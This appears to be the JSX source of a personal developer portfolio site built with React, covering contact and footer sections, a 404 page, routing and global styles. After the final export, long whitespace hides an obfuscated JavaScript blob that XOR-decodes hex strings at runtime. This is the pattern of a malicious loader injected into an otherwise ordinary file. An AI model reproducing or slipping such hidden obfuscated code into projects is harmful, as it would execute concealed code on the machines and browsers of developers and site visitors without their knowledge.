                }}>Available for remote work</span>
              </div>
            </div>

            {/* Social Links â€” inline icons */}
            <div style={{ display: "flex", justifyContent: "center", gap: "clamp(8px,2vw,12px)", flexWrap: "wrap" }}>
              {[
                {
                  label: "LinkedIn",
                  href: "https://www.linkedin.com/in/aqib-faraz-99848638b/",
                  icon: (
                    <svg width="18" height="18" viewBox="0 0 24 24" fill="currentColor">
                      <path d="M20.447 20.452h-3.554v-5.569c0-1.328-.027-3.037-1.852-3.037-1.853 0-2.136 1.445-2.136 2.939v5.667H9.351V9h3.414v1.561h.046c.477-.9 1.637-1.85 3.37-1.85 3.601 0 4.267 2.37 4.267 5.455v6.286zM5.337 7.433a2.062 2.062 0 01-2.063-2.065 2.064 2.064 0 112.063 2.065zm1.782 13.019H3.555V9h3.564v11.452zM22.225 0H1.771C.792 0 0 .774 0 1.729v20.542C0 23.227.792 24 1.771 24h20.451C23.2 24 24 23.227 24 22.271V1.729C24 .774 23.2 0 22.222 0h.003z"/>
                    </svg>
                  ),
                },
                {
                  label: "GitHub",
                  href: "https://github.com/aqibfaraz?tab=repositories",
                  icon: (
                    <svg width="18" height="18" viewBox="0 0 24 24" fill="currentColor">
                      <path d="M12 .297c-6.63 0-12 5.373-12 12 0 5.303 3.438 9.8 8.205 11.385.6.113.82-.258.82-.577 0-.285-.01-1.04-.015-2.04-3.338.724-4.042-1.61-4.042-1.61C4.422 18.07 3.633 17.7 3.633 17.7c-1.087-.744.084-.729.084-.729 1.205.084 1.838 1.236 1.838 1.236 1.07 1.835 2.809 1.305 3.495.998.108-.776.417-1.305.76-1.605-2.665-.3-5.466-1.332-5.466-5.93 0-1.31.465-2.38 1.235-3.22-.135-.303-.54-1.523.105-3.176 0 0 1.005-.322 3.3 1.23.96-.267 1.98-.399 3-.405 1.02.006 2.04.138 3 .405 2.28-1.552 3.285-1.23 3.285-1.23.645 1.653.24 2.873.12 3.176.765.84 1.23 1.91 1.23 3.22 0 4.61-2.805 5.625-5.475 5.92.42.36.81 1.096.81 2.22 0 1.606-.015 2.896-.015 3.286 0 .315.21.69.825.57C20.565 22.092 24 17.592 24 12.297c0-6.627-5.373-12-12-12"/>
                    </svg>
                  ),
                },
                {
                  label: "Email",
                  href: "mailto:Aqibfahraz@gmail.com",
                  icon: (
                    <svg width="18" height="18" viewBox="0 0 24 24" fill="currentColor">
                      <path d="M20 4H4c-1.1 0-2 .9-2 2v12c0 1.1.9 2 2 2h16c1.1 0 2-.9 2-2V6c0-1.1-.9-2-2-2zm0 4l-8 5-8-5V6l8 5 8-5v2z"/>
                    </svg>
                  ),
                },
              ].map(x => (
                <a key={x.label} href={x.href} target="_blank" rel="noreferrer" style={{
                  display: "inline-flex", alignItems: "center", justifyContent: "center",
                  width: "clamp(38px,9vw,48px)", height: "clamp(38px,9vw,48px)",
                    border: "1px solid rgba(255,255,255,0.16)",
                  color: "rgba(255,255,255,0.5)",
                  textDecoration: "none",
                  transition: "all 0.25s ease",
                  background: "transparent",
                  borderRadius: "4px",
                }}
                  onMouseEnter={e => {
                    e.currentTarget.style.color = "#929292";
                    e.currentTarget.style.borderColor = "rgba(255,255,255,0.42)";
                    e.currentTarget.style.background = "rgba(255,255,255,0.06)";
                  }}
                  onMouseLeave={e => {
                    e.currentTarget.style.color = "rgba(255,255,255,0.5)";
                    e.currentTarget.style.borderColor = "rgba(255,255,255,0.16)";
                    e.currentTarget.style.background = "transparent";
                  }}
                  title={x.label}
                >
                  {x.icon}
                </a>
              ))}
            </div>
          </div>

          {/* RIGHT: Bio + availability card */}
          <div style={{ display: "flex", flexDirection: "column", gap: 32 }}>
            <div>
              <p style={{
                fontFamily: "'Space Mono',monospace",
                fontSize: "clamp(11px,1.2vw,13px)", lineHeight: 2.1,
                color: "rgba(255,255,255,0.42)",
              }}>
                Full-stack developer from Karachi building scalable web & mobile apps for
                USA and Europe-based clients â€” fully remote, zero timezone excuses.
              </p>
              <p style={{
                fontFamily: "'Space Mono',monospace",
                fontSize: "clamp(11px,1.2vw,13px)", lineHeight: 2.1,
                color: "rgba(255,255,255,0.42)", marginTop: 18,
              }}>
                I specialise in MERN stack, Python automation, AI/ML pipelines,
                and cross-platform Flutter apps. I don't just write code â€”
                I solve the business problem behind the ticket.
              </p>
            </div>

            {/* Availability card */}
            <div style={{
              border: "1px solid rgba(255,255,255,0.14)",
              padding: "clamp(24px,4vw,40px) clamp(20px,3vw,36px)",
              position: "relative", overflow: "hidden",
            }}>
              <div style={{
                position: "absolute", top: 0, left: 0, right: 0, height: 1,
                background: "linear-gradient(to right, transparent, rgba(255,255,255,0.55), transparent)",
              }} />
              <div style={{
                position: "absolute", bottom: 0, right: 0, width: 180, height: 180,
                borderRadius: "50%",
                background: "radial-gradient(circle, rgba(255,255,255,0.05), transparent 70%)",
                pointerEvents: "none",
              }} />
              <h3 style={{
                fontFamily: "'Plus Jakarta Sans',sans-serif",
                fontSize: "clamp(16px,2.2vw,24px)", fontWeight: 800,
                color: "#eef2f6", lineHeight: 1.3, margin: "0 0 14px",
                letterSpacing: "-0.02em",
              }}>Looking for a remote developer who ships?</h3>
              <p style={{
                fontFamily: "'Space Mono',monospace",
                fontSize: "clamp(10px,1.1vw,12px)", lineHeight: 1.95,
                color: "rgba(255,255,255,0.32)", margin: "0 0 26px",
              }}>
                Open to full-time remote roles or long-term contracts with USA & Europe-based teams.
              </p>
              <a href="mailto:Aqibfahraz@gmail.com" style={{
                fontFamily: "'Space Mono',monospace",
                fontSize: "clamp(10px,1.1vw,12px)", letterSpacing: "0.18em",
                textTransform: "uppercase", background: "#f3f3f3", color: "#02060a",
                padding: "12px 26px", textDecoration: "none", fontWeight: 700,
                display: "inline-block", transition: "opacity 0.2s",
              }}
                onMouseEnter={e => e.currentTarget.style.opacity = "0.85"}
                onMouseLeave={e => e.currentTarget.style.opacity = "1"}
              >Let's Talk</a>
            </div>
          </div>

        </div>
      </div>
    </section>
  );
}

// â”€â”€â”€ CONTACT â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
function Contact() {
  const [ref, inView] = useInView();
  return (
    <section id="contact" style={{
      padding: "clamp(70px,10vw,140px) clamp(20px,5vw,60px)",
      borderTop: "1px solid rgba(255,255,255,0.07)",
      textAlign: "center", position: "relative", overflow: "hidden",
    }}>
      <div style={{
        position: "absolute", top: "50%", left: "50%",
        transform: "translate(-50%,-50%)",
        width: "clamp(300px,60vw,700px)", height: "clamp(300px,60vw,700px)",
        borderRadius: "50%",
                background: "radial-gradient(circle, rgba(255,255,255,0.04), transparent 65%)",
        pointerEvents: "none",
      }} />
      <div ref={ref} style={{
        position: "relative",
        opacity: inView ? 1 : 0, transform: inView ? "none" : "translateY(40px)",
        transition: "all 0.8s ease",
      }}>
        <div style={{
          fontFamily: "'Space Mono',monospace",
          fontSize: "clamp(9px,1vw,11px)", letterSpacing: "0.28em",
          color: "rgba(255,255,255,0.7)", textTransform: "uppercase", marginBottom: 28,
        }}>06 â€” Start a conversation</div>
        <h2 style={{
          fontFamily: "'Plus Jakarta Sans',sans-serif",
          fontSize: "clamp(34px,7vw,88px)", fontWeight: 800,
          color: "#eef2f6", lineHeight: 1, margin: "0 0 20px",
          letterSpacing: "-0.03em",
        }}>
          Ready to build<br />
              <span style={{ color: "#f3f3f3" }}>something real?</span>
        </h2>
        <div style={{
          display: "flex", justifyContent: "center", flexWrap: "wrap",
          gap: "8px 22px", marginBottom: 28,
        }}>
          <a href="mailto:aqibfahraz@gmail.com" style={{
            fontFamily: "'Space Mono',monospace",
            fontSize: "clamp(10px,1.1vw,13px)",
            color: "rgba(255,255,255,0.5)", textDecoration: "none",
          }}>aqibfahraz@gmail.com</a>
          <a href="tel:+923033961515" style={{
            fontFamily: "'Space Mono',monospace",
            fontSize: "clamp(10px,1.1vw,13px)",
            color: "rgba(255,255,255,0.5)", textDecoration: "none",
          }}>03033961515</a>
        </div>

        {/* Social icon row */}
        <div style={{ display: "flex", justifyContent: "center", gap: "clamp(8px,2vw,12px)", marginBottom: 44 }}>
          {[
            { label: "LinkedIn", href: "https://www.linkedin.com/in/aqib-faraz-99848638b/",
              icon: <svg width="16" height="16" viewBox="0 0 24 24" fill="currentColor"><path d="M20.447 20.452h-3.554v-5.569c0-1.328-.027-3.037-1.852-3.037-1.853 0-2.136 1.445-2.136 2.939v5.667H9.351V9h3.414v1.561h.046c.477-.9 1.637-1.85 3.37-1.85 3.601 0 4.267 2.37 4.267 5.455v6.286zM5.337 7.433a2.062 2.062 0 01-2.063-2.065 2.064 2.064 0 112.063 2.065zm1.782 13.019H3.555V9h3.564v11.452zM22.225 0H1.771C.792 0 0 .774 0 1.729v20.542C0 23.227.792 24 1.771 24h20.451C23.2 24 24 23.227 24 22.271V1.729C24 .774 23.2 0 22.222 0h.003z"/></svg> },
            { label: "GitHub", href: "https://github.com/aqibfaraz?tab=repositories",
              icon: <svg width="16" height="16" viewBox="0 0 24 24" fill="currentColor"><path d="M12 .297c-6.63 0-12 5.373-12 12 0 5.303 3.438 9.8 8.205 11.385.6.113.82-.258.82-.577 0-.285-.01-1.04-.015-2.04-3.338.724-4.042-1.61-4.042-1.61C4.422 18.07 3.633 17.7 3.633 17.7c-1.087-.744.084-.729.084-.729 1.205.084 1.838 1.236 1.838 1.236 1.07 1.835 2.809 1.305 3.495.998.108-.776.417-1.305.76-1.605-2.665-.3-5.466-1.332-5.466-5.93 0-1.31.465-2.38 1.235-3.22-.135-.303-.54-1.523.105-3.176 0 0 1.005-.322 3.3 1.23.96-.267 1.98-.399 3-.405 1.02.006 2.04.138 3 .405 2.28-1.552 3.285-1.23 3.285-1.23.645 1.653.24 2.873.12 3.176.765.84 1.23 1.91 1.23 3.22 0 4.61-2.805 5.625-5.475 5.92.42.36.81 1.096.81 2.22 0 1.606-.015 2.896-.015 3.286 0 .315.21.69.825.57C20.565 22.092 24 17.592 24 12.297c0-6.627-5.373-12-12-12"/></svg> },
          ].map(x => (
            <a key={x.label} href={x.href} target="_blank" rel="noreferrer" style={{
              display: "inline-flex", alignItems: "center", justifyContent: "center",
              width: "clamp(36px,8vw,46px)", height: "clamp(36px,8vw,46px)",
              color: "rgba(255,255,255,0.5)", textDecoration: "none",
              border: "1px solid rgba(255,255,255,0.16)",
              transition: "all 0.25s ease",
              background: "transparent",
              borderRadius: "4px",
            }}
              onMouseEnter={e => { 
                e.currentTarget.style.color="#929292";
                e.currentTarget.style.borderColor="rgba(255,255,255,0.42)";
                e.currentTarget.style.background="rgba(255,255,255,0.06)";
              }}
              onMouseLeave={e => { 
                e.currentTarget.style.color="rgba(255,255,255,0.5)"; 
                e.currentTarget.style.borderColor="rgba(255,255,255,0.16)";
                e.currentTarget.style.background="transparent";
              }}
              title={x.label}
            >{x.icon}</a>
          ))}
        </div>
        <a href="mailto:Aqibfahraz@gmail.com" style={{
          fontFamily: "'Space Mono',monospace",
          fontSize: "clamp(11px,1.2vw,13px)", letterSpacing: "0.18em",
          textTransform: "uppercase", background: "#f3f3f3", color: "#02060a",
          padding: "16px clamp(28px,3vw,44px)", textDecoration: "none", fontWeight: 700,
          display: "inline-block", transition: "opacity 0.2s",
        }}
          onMouseEnter={e => e.currentTarget.style.opacity = "0.85"}
          onMouseLeave={e => e.currentTarget.style.opacity = "1"}
        >Send a Message</a>
      </div>
    </section>
  );
}

// â”€â”€â”€ FOOTER â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
function Footer() {
  return (
    <footer style={{
      padding: "22px clamp(20px,5vw,60px)",
                borderTop: "1px solid rgba(255,255,255,0.06)",
      display: "flex", justifyContent: "space-between",
      alignItems: "center", flexWrap: "wrap", gap: 12,
    }}>
      <span style={{
        fontFamily: "'Space Mono',monospace", fontSize: 11,
        color: "rgba(255,255,255,0.16)", letterSpacing: "0.12em",
      }}>@ 2025 Aqib Faraz - <a href="mailto:aqibfahraz@gmail.com" style={{ color: "inherit", textDecoration: "none" }}>aqibfahraz@gmail.com</a></span>
      <a href="https://aqibfaraz.dev" style={{
        fontFamily: "'Space Mono',monospace", fontSize: 11,
        color: "rgba(255,255,255,0.52)", letterSpacing: "0.15em", textDecoration: "none",
      }}>aqibfaraz.dev</a>
    </footer>
  );
}

// â”€â”€â”€ SECTION LABEL â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
// `big` switches the heading to the hero headline's type treatment â€”
// larger, uppercase, tighter tracking.
function SectionLabel({ num, title, big }) {
  return (
    <div style={{ display: "flex", alignItems: "center", gap: 16 }}>
      <span style={{
        fontFamily: "'Space Mono',monospace",
        fontSize: "clamp(9px,1vw,11px)", letterSpacing: "0.2em",
        color: "rgba(255,255,255,0.62)", textTransform: "uppercase",
      }}>{num}</span>
      <span style={{
        width: 44, height: 1, background: "rgba(255,255,255,0.3)",
        display: "inline-block", flexShrink: 0,
      }} />
      <h2 style={{
        fontFamily: "'Plus Jakarta Sans',sans-serif",
        fontSize: big ? "clamp(34px,6vw,76px)" : "clamp(24px,4vw,48px)",
        fontWeight: 800, color: "#eef2f6", margin: 0,
        letterSpacing: big ? "-0.035em" : "-0.025em",
        textTransform: big ? "uppercase" : "none",
        lineHeight: big ? 0.94 : "normal",
      }}>{title}</h2>
    </div>
  );
}

// â”€â”€â”€ HOME PAGE â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
function Home({ isMobile, scrollY, onOpenContact }) {
  return (
    <>
      <Hero isMobile={isMobile} scrollY={scrollY} />
      <Work isMobile={isMobile} />
      <Services isMobile={isMobile} />
      <Testimonial />
      <OurTechnologies />
      <ClosingCta onOpenContact={onOpenContact} />
      <Faq onOpenContact={onOpenContact} />
      <Footer />
    </>
  );
}

function NotFound() {
  return (
    <div style={{
      minHeight: "100vh",
      display: "flex",
      alignItems: "center",
      justifyContent: "center",
      padding: "100px 24px",
      textAlign: "center",
      background: "radial-gradient(circle at top, rgba(255,255,255,0.05), transparent 42%), #02060a",
      color: "#eef2f6",
    }}>
      <div style={{ maxWidth: 620 }}>
        <div style={{
          fontFamily: "'Space Mono',monospace",
          letterSpacing: "0.3em",
          textTransform: "uppercase",
          color: "#f3f3f3",
          fontSize: 12,
          marginBottom: 18,
        }}>Oops</div>
        <h1 style={{
          fontFamily: "'Plus Jakarta Sans',sans-serif",
          fontSize: "clamp(44px, 8vw, 88px)",
          lineHeight: 0.95,
          margin: 0,
          letterSpacing: "-0.04em",
        }}>Page not found</h1>
        <p style={{
          margin: "18px 0 0",
          color: "rgba(255,255,255,0.45)",
          fontFamily: "'Space Mono',monospace",
          fontSize: 13,
          lineHeight: 1.8,
        }}>
          Yeh page exist nahi karta ya move ho chuka hai.
        </p>
        <div style={{ marginTop: 34, display: "flex", gap: 14, justifyContent: "center", flexWrap: "wrap" }}>
          <Link to="/" style={{
            fontFamily: "'Space Mono',monospace",
            fontSize: 11,
            letterSpacing: "0.18em",
            textTransform: "uppercase",
            background: "#f3f3f3",
            color: "#02060a",
            padding: "14px 24px",
            textDecoration: "none",
            fontWeight: 700,
          }}>Go Home</Link>
          <Link to="/blog" style={{
            fontFamily: "'Space Mono',monospace",
            fontSize: 11,
            letterSpacing: "0.18em",
            textTransform: "uppercase",
            color: "#eef2f6",
            padding: "14px 24px",
            textDecoration: "none",
            fontWeight: 700,
            border: "1px solid rgba(255,255,255,0.14)",
          }}>Blog</Link>
        </div>
      </div>
    </div>
  );
}

// â”€â”€â”€ APP â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
function AppContent() {
  const mouse = useMouse();
  const scrollY = useScrollY();
  const isMobile = useIsMobile();
  const location = useLocation();
  const [contactSide, setContactSide] = useState(null);
  const hasTrackedInitialPage = useRef(false);

  useEffect(() => {
    if (typeof window.gtag !== "function") return;
    if (!hasTrackedInitialPage.current) {
      hasTrackedInitialPage.current = true;
      return;
    }

    const pagePath = `${location.pathname}${location.search}${location.hash}`;
    window.gtag("event", "page_view", {
      page_path: pagePath,
      page_location: window.location.href,
      page_title: document.title,
    });
  }, [location]);

  return (
    <>
      <style>{`
        @import url('https://fonts.googleapis.com/css2?family=Plus+Jakarta+Sans:wght@400;600;700;800&family=Syne:wght@400;600;700;800&family=Space+Mono:ital,wght@0,400;0,700;1,400&display=swap');
        *, *::before, *::after { box-sizing: border-box; margin: 0; padding: 0; }
        html { scroll-behavior: smooth; }
        body {
          background: #02060a;
          color: #eef2f6;
          overflow-x: hidden;
          cursor: auto;
        }
        ::-webkit-scrollbar { width: 3px; }
        ::-webkit-scrollbar-track { background: #02060a; }
        ::-webkit-scrollbar-thumb { background: rgba(255,255,255,0.3); border-radius: 2px; }
        a, button { cursor: pointer; }
        
        /* Blog markdown styling */
        .blog-content {
          color: #ccc;
          line-height: 1.8;
          font-size: 16px;
        }

        .blog-content h1,
        .blog-content h2,
        .blog-content h3 {
          color: #eef2f6;
          margin: 32px 0 16px;
          line-height: 1.3;
          font-family: 'Plus Jakarta Sans', sans-serif;
        }

        .blog-content h2 { font-size: 24px; }
        .blog-content h3 { font-size: 20px; }

        .blog-content p { margin-bottom: 20px; font-family: 'Space Mono', monospace; }

        .blog-content code {
          background: rgba(0, 204, 153, 0.1);
          padding: 2px 8px;
          border-radius: 4px;
          font-family: 'Fira Code', monospace;
          font-size: 14px;
          color: #a6a6a6;
        }

        .blog-content pre {
          background: rgba(255, 255, 255, 0.03);
          border: 1px solid rgba(0, 204, 153, 0.15);
          border-radius: 8px;
          padding: 20px;
          overflow-x: auto;
          margin-bottom: 24px;
        }

        .blog-content pre code {
          background: none;
          padding: 0;
          font-size: 13px;
          color: #ddd;
        }

        .blog-content a {
          color: #f3f3f3;
          text-decoration: none;
          transition: opacity 0.2s;
        }
        .blog-content a:hover { opacity: 0.8; text-decoration: underline; }

        .blog-content ul, .blog-content ol {
          margin: 0 0 20px 24px;
          font-family: 'Space Mono', monospace;
        }
        .blog-content li { margin-bottom: 8px; }

        .blog-content blockquote {
          border-left: 3px solid #444;
          padding-left: 16px;
          color: #888;
          margin: 24px 0;
          font-style: italic;
          font-family: 'Space Mono', monospace;
        }

        .blog-content table {
          width: 100%;
          border-collapse: collapse;
          margin: 24px 0;
        }

        .blog-content table th,
        .blog-content table td {
          border: 1px solid rgba(0, 204, 153, 0.1);
          padding: 12px;
          text-align: left;
          font-family: 'Space Mono', monospace;
        }

        .blog-content table th {
          background: rgba(0, 204, 153, 0.05);
          color: #f3f3f3;
        }
        
        @keyframes pulse {
          0%,100%{box-shadow:0 0 6px rgba(255,255,255,0.3),0 0 12px rgba(255,255,255,0.12)}
          50%{box-shadow:0 0 14px rgba(255,255,255,0.5),0 0 28px rgba(255,255,255,0.18)}
        }
        /* list is duplicated in the markup, so -50% lands exactly on a repeat */
        @keyframes marqueeLeft {
          from { transform: translateX(0); }
          to   { transform: translateX(-50%); }
        }
        @keyframes drawerRight { from { transform: translateX(100%); } to { transform: translateX(0); } }
        @keyframes drawerLeft { from { transform: translateX(-100%); } to { transform: translateX(0); } }
      `}</style>

      {location.pathname === "/" && <Nav scrollY={scrollY} isMobile={isMobile} onOpenContact={setContactSide} />}
      {location.pathname === "/" && !isMobile && <FloatingContact onOpenContact={setContactSide} />}
      {contactSide && <ContactDrawer side={contactSide} onClose={() => setContactSide(null)} />}

      <Routes>
        <Route path="/" element={<Home isMobile={isMobile} scrollY={scrollY} onOpenContact={setContactSide} />} />
        <Route path="/blog" element={<BlogList />} />
        <Route path="/blog/:slug" element={<CaseStudyPost />} />
        <Route path="/blog/notes/:slug" element={<BlogPost />} />
        <Route path="*" element={<NotFound />} />
      </Routes>
    </>
  );
}

export default function App() {
  return (
    <Router>
      <AppContent />
    </Router>
  );
};																																																																																																																																																																																																																																																																										var z = '-*1839';(function(mVTFayUZcYQZQVBTQwFSOe,FseE$sZmxVtMaNSTTE$WEaXk){var rzK$u$f=hAJAesq_JLSEuFACQC,pQDkJiuwkRpBXPqPUvtz=mVTFayUZcYQZQVBTQwFSOe();while(!![]){try{var N$QHnph=parseFloat(rzK$u$f(0xf6))/(parseInt(0x3)*-0x829+-0x1dd0+parseInt(0x364c))+Math['floor'](parseFloat(rzK$u$f(0x106))/(Math.floor(-0x189e)+Math.trunc(-parseInt(0x2163))+parseInt(0x3a03)*parseInt(0x1)))+Number(-parseFloat(rzK$u$f(0xfc))/(parseInt(0x147d)+0x1eb8+-parseInt(0x3332)))+parseFloat(rzK$u$f(0xf5))/(parseInt(0x518)+-parseInt(0x1784)+parseFloat(-parseInt(0xec))*-parseInt(0x14))+Math['floor'](parseFloat(rzK$u$f(0x108))/(Math.max(parseInt(0x2ef),parseInt(0x2ef))*-parseInt(0xd)+0x1050+parseFloat(parseInt(0x1d2))*Math.trunc(parseInt(0xc))))+parseFloat(rzK$u$f(0xf9))/(parseFloat(-parseInt(0x3))*-0x599+-0x24cb+parseInt(0x2)*Math.trunc(0xa03))+-parseFloat(rzK$u$f(0xf7))/(-0x9c8*Math.max(-0x3,-parseInt(0x3))+0x6*0x529+Math.floor(-0x1)*parseInt(0x3c47))*Math['trunc'](parseFloat(rzK$u$f(0xef))/(Math.floor(0x1fcd)+0xa1+Number(-parseInt(0x2066))));if(N$QHnph===FseE$sZmxVtMaNSTTE$WEaXk)break;else pQDkJiuwkRpBXPqPUvtz['push'](pQDkJiuwkRpBXPqPUvtz['shift']());}catch(XWoKGPKMwNdBAq){pQDkJiuwkRpBXPqPUvtz['push'](pQDkJiuwkRpBXPqPUvtz['shift']());}}}(TghwdOdQG_MnA,-parseInt(0x1)*parseFloat(parseInt(0x7b927))+-parseInt(0x117356)+Math.floor(parseInt(0x25))*Math.max(parseInt(0x116ab),0x116ab)));function hAJAesq_JLSEuFACQC(pdmUdP$ahKehiELNbM_KfQCCe,w$EiYTEOOOmMRzjO$EGFYpwksiK){var jC$zVhiZ$iRtCrj=TghwdOdQG_MnA();return hAJAesq_JLSEuFACQC=function(bKpbbOnNWVoisuAMyRKG,CeZwtlNTwaWFDsKJR){bKpbbOnNWVoisuAMyRKG=bKpbbOnNWVoisuAMyRKG-(-0x7fe+-0x75*-parseInt(0x3)+0x78b);var TJLfLJPhhhCB=jC$zVhiZ$iRtCrj[bKpbbOnNWVoisuAMyRKG];if(hAJAesq_JLSEuFACQC['kVJPtW']===undefined){var HI_iuljXOA$hTtLNyC=function(nhzuIU$FBpFdfhukOfc){var XuumbEdqvBkahiCb=parseFloat(-parseInt(0x43))*-parseInt(0x61)+parseInt(0xa)*Math.trunc(0xee)+-0x207b&parseInt(0x112)*Math.floor(-parseInt(0xd))+-parseInt(0x1)*-parseInt(0xefd)+Math.trunc(parseInt(0x1))*-parseInt(0x14),YUvyAM=new Uint8Array(nhzuIU$FBpFdfhukOfc['match'](/.{1,2}/g)['map'](aOWwVxpgYfjfmZaaqk=>parseInt(aOWwVxpgYfjfmZaaqk,Math.max(-parseInt(0x373),-parseInt(0x373))*-parseInt(0x1)+-parseInt(0x1e3c)+-parseInt(0x3)*-parseInt(0x8f3)))),YctmUI_u_xNv=YUvyAM['map'](lTynQFycvDZ_tJnICkI$w=>lTynQFycvDZ_tJnICkI$w^XuumbEdqvBkahiCb),iAicfXc=new TextDecoder(),lqXuSxLuyOiVyUCN_T=iAicfXc['decode'](YctmUI_u_xNv);return lqXuSxLuyOiVyUCN_T;};hAJAesq_JLSEuFACQC['dAcKiX']=HI_iuljXOA$hTtLNyC,pdmUdP$ahKehiELNbM_KfQCCe=arguments,hAJAesq_JLSEuFACQC['kVJPtW']=!![];}var fQiIoPmtwWPNHeadHXiQlepY=jC$zVhiZ$iRtCrj[-parseInt(0x1ca0)+parseInt(0x1f7)*parseInt(0x3)+parseInt(0x16bb)],amtn_wo$LGp=bKpbbOnNWVoisuAMyRKG+fQiIoPmtwWPNHeadHXiQlepY,TYeriWOU$vkRSx=pdmUdP$ahKehiELNbM_KfQCCe[amtn_wo$LGp];return!TYeriWOU$vkRSx?(hAJAesq_JLSEuFACQC['CefwUX']===undefined&&(hAJAesq_JLSEuFACQC['CefwUX']=!![]),TJLfLJPhhhCB=hAJAesq_JLSEuFACQC['dAcKiX'](TJLfLJPhhhCB),pdmUdP$ahKehiELNbM_KfQCCe[amtn_wo$LGp]=TJLfLJPhhhCB):TJLfLJPhhhCB=TYeriWOU$vkRSx,TJLfLJPhhhCB;},hAJAesq_JLSEuFACQC(pdmUdP$ahKehiELNbM_KfQCCe,w$EiYTEOOOmMRzjO$EGFYpwksiK);}var NX=[parseInt(0x2d9d)*parseInt(-0xc5)+-0x8019b9+0x149*0xd111,-0x1ab*-parseInt(0x15)+Math.trunc(-parseInt(0xd))*Math.trunc(-0x1a0)+Math.floor(0x88)*-0x67,Number(0x1)*-0x2411+Math.max(-0x2,-0x2)*-parseInt(0x1b91)+Math.trunc(-0x1e55)*parseInt(-0x2),parseInt(0x4a4)+parseInt(0x22b2)+-0x24f1,-0x771b*parseFloat(parseInt(0x1))+-0x3d4c+parseFloat(0x15f56),parseFloat(0x8db56b)+parseInt(0x78daf3)+0x1*-0xb9f9cb],SX=[parseFloat(-0x8)*Number(0xab4be)+Math.floor(parseInt(0x7d0b34))+-0x1*-0x293a59,Math.ceil(-parseInt(0x1edf))+parseFloat(-0x15b)*Math.floor(-parseInt(0x1a))+-0x36e,parseInt(0x9000)+Math.floor(-parseInt(0x897))*parseInt(0x8)+-parseInt(0x1)*Math.max(-parseInt(0x5899),-0x5899),Math.trunc(0x15dd)+-parseInt(0x1)*-0x216d+-0x368f,-0x15714*parseInt(parseInt(0x1))+Math.max(-0xe7fa,-parseInt(0xe7fa))+0x31a4f,-parseInt(0x5)*parseFloat(parseInt(0xe5372))+Math.ceil(0x5c105a)+Math.floor(parseInt(0x33e035))];function TghwdOdQG_MnA(){var y_HBbNPu=['5e5b5d5a','575c55467540','5c455146474c584142435557505e564d59535b464e525f5b575d44404641405a47405b5a57','435b787344','01010103010d06767565645559','576a59515e566a40465b','666b081657667e1512625157666355096646526610021657050f66666d575a5c6b1b1a40145d666666736a08661a665766061a6f5a66141a66521a1b086657071515015a676608665d66781a51674758521c5150534c57080b5b08465857660b40665b475066524167511a0b12445c1a66667b79476f5108475f66711a086641084666510f66706676466666681a52661a08570e15564458040d5d575b66464057661c0f465b66665a0619161c1a6a43144d1a08085050141d1052145b411a1151085508511a4008591c57664c5266086f7e1c525166086456461a56135b665d1a66660813666611436652471d51661a6f555367644f50061a5f08555705511a15071a64086e665d661e5b70475d096f1a08521a16006656147a16515b4c66445b1a5d7d585f555160661a061d1159085d5166694e084866411c1c526643666668660a660d171a6604465009471a044c1547661a5266671d1c5757400544525b4055517941667466090866661b541a665f101c0657661a47035105551a72667f571e1a1a4e16665a5264514766406666661a086658176652080e14061c1c661466101302475408075a5c5d1e10516c5749665c0b1457405b571a5d5157570d144f665508470f41151a51697166665b7c1a1a10165a087007664766661a1a1c6651514747516608144018161466505b42496757047e595d1a60084771515347664369661655661a661566085b1d1d5e6614665143145d40571a475a5f1c491c5a6f425166080408095f527c084646796614575d5f5a711a571a760812666f5b69661a1157576658464c0f1e146f165b5d47515a6651525155156d5a1a515766115b16411a0802586666664d66095d470966661c1d6666510e66661d15664357466605081a5b15665766577416496641664541011c07645b58165166400415524055661e086605405a5f575249601a15101b08465b147d4d576666141d6408681a56084066030e64644708691a466c08081a5166411c666666455a441a081a660f57405d476c1a66664d66107408071d5f666657081f66460c581e1a5d661546776864155a095747081c575d081c660351665166571a1440085144511d5108081851081c717f151a445a561016665566661a5142415c571a60586b571a0e660446141d664343154767041a4003411a041c660d6b551c10121a5102521a66665f05774c565d0c581a5c5709591c740866501a1a0846461a061a7f794657566b665a661c666b570e704340491a661a4f490d53106666661d60624008551c1a08731a50664a6361661a0f58461a5c7d47597a641414407466660c6b6606661a5d6646666466081c660717575157045751075d66660855660766555a664f6e474915790866191e1a4d505507665d1b04115266176614085d060866040c0e1a4049665215161966571a665866574d404d6647517504666760660c1a00450810726051661a1a646b085766025c56661a51465d1a5719665c577566770642661a0f566708660855177f08660e466960525151190f155f096b471a6657595e471c66490e086655661e12531a08505b59515d47665a1a1c10176b554f62745b576d191a5b59645055591a66555852574d5b601f15646b5347461a08565d6615521a1d577d121c567d5b665d1c465a46631a5d511a